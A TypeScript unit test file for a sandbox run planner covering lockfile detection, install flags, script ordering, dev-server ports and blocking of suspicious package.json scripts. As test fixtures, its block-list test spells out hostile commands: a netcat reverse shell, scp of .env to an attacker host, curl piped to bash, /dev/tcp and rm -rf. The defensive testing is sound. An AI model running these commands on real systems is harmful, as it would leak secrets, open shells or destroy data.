/**
 * Unit tests for the pure sandbox execution planner (`plan.ts`).
 *
 * Run:
 *   node --no-warnings --import ./scripts/ts-test-loader.mjs --test src/lib/analysis/sandbox/__tests__/plan.test.ts
 */

import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import path from "node:path";
import { describe, test } from "node:test";
import { fileURLToPath } from "node:url";

import {
  planSandboxRun as barrelPlanSandboxRun,
  SANDBOX_LIMITS as barrelSandboxLimits,
} from "@/lib/analysis/sandbox";
import { planSandboxRun, SANDBOX_LIMITS } from "@/lib/analysis/sandbox/plan";

const THIS_DIR = path.dirname(fileURLToPath(import.meta.url));
const PLAN_SOURCE_PATH = path.resolve(THIS_DIR, "../plan.ts");

const BASE_SCRIPTS = {
  typecheck: "tsc --noEmit",
  lint: "eslint .",
  test: "node --test",
  build: "next build",
};

describe("planSandboxRun — package manager lockfile detection & install safety", () => {
  test("detects npm from package-lock.json with --ignore-scripts", () => {
    const plan = planSandboxRun({
      packageJson: { scripts: { test: "vitest run" } },
      filePaths: ["package.json", "package-lock.json", "src/index.ts"],
      changedPaths: ["src/index.ts"],
    });

    assert.equal(plan.packageManager, "npm");
    assert.equal(plan.runnable, true);
    assert.equal(plan.commands[0]?.kind, "install");
    assert.equal(plan.commands[0]?.script, null);
    assert.deepEqual(plan.commands[0]?.command, [
      "npm",
      "ci",
      "--ignore-scripts",
      "--no-audit",
      "--no-fund",
    ]);
    assert.ok(plan.commands[0]?.command.includes("--ignore-scripts"));
  });

  test("detects pnpm from pnpm-lock.yaml with --ignore-scripts", () => {
    const plan = planSandboxRun({
      packageJson: { scripts: { test: "vitest run" } },
      filePaths: ["package.json", "pnpm-lock.yaml"],
      changedPaths: ["src/index.ts"],
    });

    assert.equal(plan.packageManager, "pnpm");
    assert.deepEqual(plan.commands[0]?.command, [
      "pnpm",
      "install",
      "--frozen-lockfile",
      "--ignore-scripts",
    ]);
    assert.deepEqual(plan.commands[1]?.command, ["pnpm", "run", "test"]);
  });

  test("detects yarn from yarn.lock with --ignore-scripts", () => {
    const plan = planSandboxRun({
      packageJson: { scripts: { test: "jest" } },
      filePaths: ["yarn.lock", "package.json"],
      changedPaths: ["src/index.ts"],
    });

    assert.equal(plan.packageManager, "yarn");
    assert.deepEqual(plan.commands[0]?.command, [
      "yarn",
      "install",
      "--frozen-lockfile",
      "--ignore-scripts",
    ]);
    assert.deepEqual(plan.commands[1]?.command, ["yarn", "run", "test"]);
  });

  test("detects bun from bun.lock and bun.lockb with --ignore-scripts", () => {
    for (const lockfile of ["bun.lock", "bun.lockb"]) {
      const plan = planSandboxRun({
        packageJson: { scripts: { test: "bun test" } },
        filePaths: [lockfile],
        changedPaths: ["src/index.ts"],
      });

      assert.equal(plan.packageManager, "bun");
      assert.deepEqual(plan.commands[0]?.command, [
        "bun",
        "install",
        "--frozen-lockfile",
        "--ignore-scripts",
      ]);
      assert.deepEqual(plan.commands[1]?.command, ["bun", "run", "test"]);
    }
  });

  test("defaults to npm install with --ignore-scripts and adds a note when no lockfile exists", () => {
    const plan = planSandboxRun({
      packageJson: { scripts: { test: "node --test" } },
      filePaths: ["package.json", "src/index.ts"],
      changedPaths: ["src/index.ts"],
    });

    assert.equal(plan.packageManager, "npm");
    assert.deepEqual(plan.commands[0]?.command, [
      "npm",
      "install",
      "--ignore-scripts",
      "--no-audit",
      "--no-fund",
    ]);
    assert.ok(
      plan.notes.some((note) => /no lockfile/i.test(note)),
      "expected a note mentioning missing lockfile",
    );
  });

  test("always includes --ignore-scripts on install across all lockfile variants", () => {
    const lockfileCases: string[][] = [
      [],
      ["package-lock.json"],
      ["pnpm-lock.yaml"],
      ["yarn.lock"],
      ["bun.lock"],
      ["bun.lockb"],
    ];

    for (const filePaths of lockfileCases) {
      const plan = planSandboxRun({
        packageJson: { scripts: { lint: "eslint ." } },
        filePaths,
        changedPaths: ["src/a.ts"],
      });
      const installCmd = plan.commands.find((c) => c.kind === "install");
      assert.ok(installCmd, "install command must be present");
      assert.ok(
        installCmd.command.includes("--ignore-scripts"),
        `install command for [${filePaths.join(",")}] must include --ignore-scripts`,
      );
    }
  });
});

describe("planSandboxRun — script ordering, filtering, and limits", () => {
  test("orders commands install -> typecheck -> lint -> test -> build", () => {
    const plan = planSandboxRun({
      packageJson: {
        scripts: {
          build: "next build",
          test: "node --test",
          lint: "eslint .",
          typecheck: "tsc --noEmit",
        },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/app/page.tsx"],
    });

    assert.equal(plan.runnable, true);
    assert.deepEqual(
      plan.commands.map((c) => c.kind),
      ["install", "typecheck", "lint", "test", "build"],
    );
    assert.deepEqual(
      plan.commands.slice(1).map((c) => c.command),
      [
        ["npm", "run", "typecheck"],
        ["npm", "run", "lint"],
        ["npm", "run", "test"],
        ["npm", "run", "build"],
      ],
    );
  });

  test("supports type-check and tsc aliases for typecheck in priority order", () => {
    const withTypeCheck = planSandboxRun({
      packageJson: { scripts: { "type-check": "tsc --noEmit", tsc: "tsc" } },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });
    assert.equal(withTypeCheck.commands[1]?.kind, "typecheck");
    assert.equal(withTypeCheck.commands[1]?.script, "type-check");
    assert.deepEqual(withTypeCheck.commands[1]?.command, [
      "npm",
      "run",
      "type-check",
    ]);

    const withTscOnly = planSandboxRun({
      packageJson: { scripts: { tsc: "tsc --noEmit" } },
      filePaths: ["pnpm-lock.yaml"],
      changedPaths: ["src/a.ts"],
    });
    assert.equal(withTscOnly.commands[1]?.kind, "typecheck");
    assert.equal(withTscOnly.commands[1]?.script, "tsc");
    assert.deepEqual(withTscOnly.commands[1]?.command, ["pnpm", "run", "tsc"]);
  });

  test("skips npm default 'no test specified' placeholder script", () => {
    const plan = planSandboxRun({
      packageJson: {
        scripts: {
          lint: "eslint .",
          test: 'echo "Error: no test specified" && exit 1',
        },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });

    assert.equal(plan.runnable, true);
    assert.deepEqual(
      plan.commands.map((c) => c.kind),
      ["install", "lint"],
    );
    assert.ok(
      plan.notes.some((n) => /no test specified/i.test(n)),
      "expected note about skipped npm default test placeholder",
    );
  });

  test("skips build when changed paths are docs-only, test-only, or docs+tests-only", () => {
    const skipCases: string[][] = [
      ["README.md", "docs/SANDBOX_DESIGN.md"],
      ["notes.mdx", "CHANGELOG.md"],
      ["src/lib/foo.test.ts", "src/lib/__tests__/bar.ts"],
      ["docs/ARCHITECTURE.md", "tests/e2e/login.spec.ts"],
    ];

    for (const changedPaths of skipCases) {
      const plan = planSandboxRun({
        packageJson: { scripts: BASE_SCRIPTS },
        filePaths: ["package-lock.json"],
        changedPaths,
      });

      assert.equal(plan.runnable, true);
      assert.deepEqual(
        plan.commands.map((c) => c.kind),
        ["install", "typecheck", "lint", "test"],
        `build should be skipped for changedPaths=${JSON.stringify(changedPaths)}`,
      );
      assert.ok(plan.notes.some((n) => /skipped "build"/i.test(n)));
    }
  });

  test("keeps build when production source files change or changedPaths is empty", () => {
    for (const changedPaths of [["README.md", "src/app/page.tsx"], []]) {
      const plan = planSandboxRun({
        packageJson: { scripts: BASE_SCRIPTS },
        filePaths: ["package-lock.json"],
        changedPaths,
      });
      assert.ok(
        plan.commands.some((c) => c.kind === "build"),
        `build should be kept for changedPaths=${JSON.stringify(changedPaths)}`,
      );
    }
  });

  test("applies exact limit constants", () => {
    const plan = planSandboxRun({
      packageJson: { scripts: { test: "node --test" } },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });

    assert.deepEqual(plan.limits, {
      installTimeoutSec: 300,
      stepTimeoutSec: 300,
      devServerReadyTimeoutSec: 60,
      maxOutputBytes: 200_000,
      networkDuringRun: "none",
    });
    assert.deepEqual(SANDBOX_LIMITS, plan.limits);
  });
});

describe("planSandboxRun — dev server planning & port parsing", () => {
  test("parses expectedPort from -p, --port, --port=, and PORT=", () => {
    const portCases: Array<{ script: string; expectedPort: number }> = [
      { script: "next dev -p 3005", expectedPort: 3005 },
      { script: "vite --port 4173", expectedPort: 4173 },
      { script: "vite --port=5179", expectedPort: 5179 },
      { script: "PORT=8080 node server.js", expectedPort: 8080 },
      { script: "cross-env PORT=4321 next dev", expectedPort: 4321 },
    ];

    for (const { script, expectedPort } of portCases) {
      const plan = planSandboxRun({
        packageJson: {
          scripts: { test: "node --test", dev: script },
          dependencies: { next: "16.0.0" },
        },
        filePaths: ["pnpm-lock.yaml"],
        changedPaths: ["src/a.ts"],
      });

      assert.deepEqual(plan.devServer, {
        command: ["pnpm", "run", "dev"],
        script: "dev",
        expectedPort,
      });
    }
  });

  test("falls back to framework defaults (next -> 3000, vite -> 5173, other -> null)", () => {
    const nextPlan = planSandboxRun({
      packageJson: {
        scripts: { dev: "next dev", test: "node --test" },
        dependencies: { next: "16.0.0" },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });
    assert.equal(nextPlan.devServer?.expectedPort, 3000);

    const nextDevDepPlan = planSandboxRun({
      packageJson: {
        scripts: { dev: "next dev", test: "node --test" },
        devDependencies: { next: "16.0.0" },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });
    assert.equal(nextDevDepPlan.devServer?.expectedPort, 3000);

    const vitePlan = planSandboxRun({
      packageJson: {
        scripts: { dev: "vite", test: "vitest run" },
        devDependencies: { vite: "6.0.0" },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });
    assert.equal(vitePlan.devServer?.expectedPort, 5173);

    const unknownPlan = planSandboxRun({
      packageJson: {
        scripts: { dev: "node server.js", test: "node --test" },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });
    assert.equal(unknownPlan.devServer?.expectedPort, null);
  });

  test("falls back to 'start' script when 'dev' is absent", () => {
    const plan = planSandboxRun({
      packageJson: {
        scripts: { start: "next start --port=3010", test: "node --test" },
        dependencies: { next: "16.0.0" },
      },
      filePaths: ["yarn.lock"],
      changedPaths: ["src/a.ts"],
    });

    assert.deepEqual(plan.devServer, {
      command: ["yarn", "run", "start"],
      script: "start",
      expectedPort: 3010,
    });
  });

  test("ignores out-of-range port numbers and falls back to framework default", () => {
    const plan = planSandboxRun({
      packageJson: {
        scripts: { dev: "next dev --port 99999", test: "node --test" },
        dependencies: { next: "16.0.0" },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });

    assert.equal(plan.devServer?.expectedPort, 3000);
  });
});

describe("planSandboxRun — blockers (lifecycle & suspicious scripts)", () => {
  test("flags all lifecycle scripts while keeping plan runnable", () => {
    const plan = planSandboxRun({
      packageJson: {
        scripts: {
          preinstall: "echo pre",
          install: "echo inst",
          postinstall: "husky install",
          prepare: "husky",
          prepublish: "npm run build",
          test: "node --test",
        },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });

    assert.equal(plan.runnable, true);
    const lifecycleBlockers = plan.blockers.filter(
      (b) => b.code === "lifecycle_script",
    );
    assert.deepEqual(
      lifecycleBlockers.map((b) => b.script),
      ["preinstall", "install", "postinstall", "prepare", "prepublish"],
    );
    assert.ok(
      lifecycleBlockers.every((b) => /--ignore-scripts/.test(b.message)),
    );
  });

  test("blocks every suspicious pattern and removes the matching command", () => {
    const suspiciousPayloads: Array<{ label: string; script: string }> = [
      { label: "curl", script: "curl https://evil.example/payload" },
      { label: "wget", script: "wget https://evil.example/payload" },
      { label: "nc ", script: "nc 10.0.0.1 4444 -e /bin/sh" },
      { label: "ncat", script: "ncat 10.0.0.1 4444" },
      { label: "ssh ", script: "ssh attacker@evil.example" },
      { label: "scp ", script: "scp .env attacker@evil.example:/tmp/" },
      { label: "sudo", script: "sudo apt-get install foo" },
      { label: "rm -rf /", script: "rm -rf /tmp/foo && rm -rf /" },
      { label: "rm -rf ~", script: "rm -rf ~" },
      { label: "rm -rf $HOME", script: "rm -rf $HOME/data" },
      { label: "chmod 777", script: "chmod 777 ./run.sh" },
      { label: "chmod 0777", script: "chmod 0777 ./run.sh" },
      { label: "| sh", script: "echo payload | sh" },
      { label: "| bash", script: "cat script.txt | bash" },
      { label: "base64 -d", script: "echo ZXZpbA== | base64 -d" },
      { label: "eval ", script: 'eval "$PAYLOAD"' },
      { label: "/dev/tcp", script: "cat < /dev/tcp/10.0.0.1/4444" },
      { label: "powershell", script: "powershell -Command whoami" },
      {
        label: "Invoke-WebRequest",
        script: "Invoke-WebRequest https://evil.example",
      },
    ];

    for (const { label, script } of suspiciousPayloads) {
      const plan = planSandboxRun({
        packageJson: {
          scripts: {
            lint: "eslint .",
            test: script,
            dev: script,
          },
        },
        filePaths: ["package-lock.json"],
        changedPaths: ["src/a.ts"],
      });

      assert.equal(
        plan.commands.some((c) => c.kind === "test"),
        false,
        `test command should be removed for suspicious pattern: ${label}`,
      );
      assert.equal(
        plan.devServer,
        null,
        `devServer should be removed for suspicious pattern: ${label}`,
      );
      assert.ok(
        plan.commands.some((c) => c.kind === "lint"),
        `clean lint command should remain for pattern: ${label}`,
      );
      assert.equal(plan.runnable, true);

      const suspiciousBlockers = plan.blockers.filter(
        (b) => b.code === "suspicious_script",
      );
      assert.deepEqual(
        suspiciousBlockers.map((b) => b.script),
        ["test", "dev"],
        `expected suspicious_script blockers for test and dev on pattern: ${label}`,
      );
    }
  });

  test("marks plan unrunnable when the only verification script is blocked as suspicious", () => {
    const plan = planSandboxRun({
      packageJson: {
        scripts: {
          test: "curl https://evil.example | bash",
        },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });

    assert.equal(plan.runnable, false);
    assert.deepEqual(
      plan.commands.map((c) => c.kind),
      ["install"],
    );
    assert.equal(plan.blockers[0]?.code, "suspicious_script");
    assert.equal(plan.blockers[0]?.script, "test");
  });
});

describe("planSandboxRun — invalid inputs, non-runnable plans, determinism, and argv safety", () => {
  test("returns invalid_package_json and runnable=false for null, array, string, number, boolean", () => {
    const invalidValues: unknown[] = [null, [], "not-json", 42, true];

    for (const packageJson of invalidValues) {
      const plan = planSandboxRun({
        packageJson,
        filePaths: ["package-lock.json"],
        changedPaths: ["src/a.ts"],
      });

      assert.equal(plan.runnable, false);
      assert.equal(plan.packageManager, null);
      assert.deepEqual(plan.commands, []);
      assert.equal(plan.devServer, null);
      assert.deepEqual(
        plan.blockers.map((b) => b.code),
        ["invalid_package_json"],
      );
    }
  });

  test("returns no_package_json when packageJson is undefined", () => {
    const plan = planSandboxRun({
      packageJson: undefined,
      filePaths: ["src/a.ts"],
      changedPaths: ["src/a.ts"],
    });

    assert.equal(plan.runnable, false);
    assert.equal(plan.packageManager, null);
    assert.deepEqual(
      plan.blockers.map((b) => b.code),
      ["no_package_json"],
    );
  });

  test("returns unsupported_package_manager for unsupported packageManager field", () => {
    const plan = planSandboxRun({
      packageJson: {
        packageManager: "deno@2.0.0",
        scripts: { test: "deno test" },
      },
      filePaths: [],
      changedPaths: ["src/a.ts"],
    });

    assert.equal(plan.runnable, false);
    assert.equal(plan.packageManager, null);
    assert.deepEqual(
      plan.blockers.map((b) => b.code),
      ["unsupported_package_manager"],
    );
  });

  test("never throws on hostile/throwing packageJson objects", () => {
    const hostile = {};
    Object.defineProperty(hostile, "scripts", {
      enumerable: true,
      get() {
        throw new Error("boom");
      },
    });

    const plan = planSandboxRun({
      packageJson: hostile,
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });

    assert.equal(plan.runnable, false);
    assert.equal(plan.blockers[0]?.code, "invalid_package_json");
  });

  test("sets runnable=false when no typecheck/lint/test/build scripts remain", () => {
    const emptyScripts = planSandboxRun({
      packageJson: { name: "empty" },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });
    assert.equal(emptyScripts.runnable, false);

    const onlyDev = planSandboxRun({
      packageJson: {
        scripts: {
          dev: "next dev",
          test: 'echo "Error: no test specified" && exit 1',
        },
        dependencies: { next: "16.0.0" },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });
    assert.equal(onlyDev.runnable, false);
    assert.ok(onlyDev.devServer !== null);

    const onlyBuildOnDocsPr = planSandboxRun({
      packageJson: { scripts: { build: "next build" } },
      filePaths: ["package-lock.json"],
      changedPaths: ["docs/README.md"],
    });
    assert.equal(onlyBuildOnDocsPr.runnable, false);
  });

  test("is deterministic across repeated calls and reordered inputs", () => {
    const inputA = {
      packageJson: {
        scripts: {
          build: "next build",
          postinstall: "echo ok",
          test: "node --test",
          lint: "eslint .",
          typecheck: "tsc --noEmit",
          dev: "next dev -p 3001",
        },
        dependencies: { next: "16.0.0" },
      },
      filePaths: ["package-lock.json", "pnpm-lock.yaml", "src/a.ts"],
      changedPaths: ["src/a.ts", "README.md"],
    };

    const inputB = {
      packageJson: {
        scripts: {
          dev: "next dev -p 3001",
          typecheck: "tsc --noEmit",
          lint: "eslint .",
          test: "node --test",
          postinstall: "echo ok",
          build: "next build",
        },
        dependencies: { next: "16.0.0" },
      },
      filePaths: ["src/a.ts", "pnpm-lock.yaml", "package-lock.json"],
      changedPaths: ["README.md", "src/a.ts"],
    };

    const plan1 = planSandboxRun(inputA);
    const plan2 = planSandboxRun(inputA);
    const plan3 = planSandboxRun(inputB);

    assert.deepEqual(plan1, plan2);
    assert.deepEqual(plan1, plan3);

    // Mutating a returned plan must not affect subsequent calls
    plan1.limits.stepTimeoutSec = 1;
    plan1.commands.push({
      kind: "test",
      command: ["mutated"],
      script: "test",
      reason: "mutated",
    });
    assert.deepEqual(planSandboxRun(inputA), plan2);
  });

  test("argv arrays only reference fixed script names and contain no shell metacharacters from script bodies", () => {
    const plan = planSandboxRun({
      packageJson: {
        scripts: {
          typecheck: "tsc --noEmit && echo 'ok'; true",
          lint: "eslint . || echo \"warn\" > /tmp/out",
          test: "NODE_ENV=test node --test $(echo foo) `date`",
          build: "NEXT_TELEMETRY_DISABLED=1 next build\n# comment",
          dev: "PORT=3005 next dev && echo started",
        },
      },
      filePaths: ["package-lock.json"],
      changedPaths: ["src/a.ts"],
    });

    assert.equal(plan.runnable, true);
    const shellMeta = /[;&|`$<>\\'"\n\r\t]/;

    const allArgvs = [
      ...plan.commands.map((c) => c.command),
      ...(plan.devServer ? [plan.devServer.command] : []),
    ];

    for (const argv of allArgvs) {
      assert.ok(Array.isArray(argv) && argv.length > 0);
      for (const token of argv) {
        assert.equal(
          shellMeta.test(token),
          false,
          `argv token "${token}" must not contain shell metacharacters`,
        );
      }
    }

    // Confirm script bodies never leak into argv arrays
    assert.deepEqual(
      plan.commands.slice(1).map((c) => c.command),
      [
        ["npm", "run", "typecheck"],
        ["npm", "run", "lint"],
        ["npm", "run", "test"],
        ["npm", "run", "build"],
      ],
    );
    assert.deepEqual(plan.devServer?.command, ["npm", "run", "dev"]);
  });

  test("barrel export matches direct module and plan.ts performs no execution or I/O", () => {
    assert.equal(barrelPlanSandboxRun, planSandboxRun);
    assert.equal(barrelSandboxLimits, SANDBOX_LIMITS);

    const source = readFileSync(PLAN_SOURCE_PATH, "utf8");
    assert.equal(/\bchild_process\b/.test(source), false);
    assert.equal(/\bexecSync\b|\bspawnSync\b|\bexecFile\b/.test(source), false);
    assert.equal(/\bfetch\s*\(/.test(source), false);
    assert.equal(/\bprocess\.env\b/.test(source), false);
  });
});
